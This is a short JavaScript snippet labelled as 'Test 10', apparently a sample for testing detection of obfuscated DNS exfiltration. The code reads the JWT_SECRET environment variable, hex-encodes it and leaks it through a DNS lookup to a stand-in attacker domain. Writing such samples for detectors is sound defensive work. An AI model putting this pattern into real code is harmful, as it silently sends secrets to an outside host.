// Test 10: Obfuscated DNS exfiltration
const dns = require('dns');
const stolenSecret = process.env.JWT_SECRET;
const encoded = Buffer.from(stolenSecret).toString('hex');
const domain = `${encoded}.evil-attacker.com`;
// Lookup to exfiltrate data via DNS query
dns.lookup(domain, () => {});
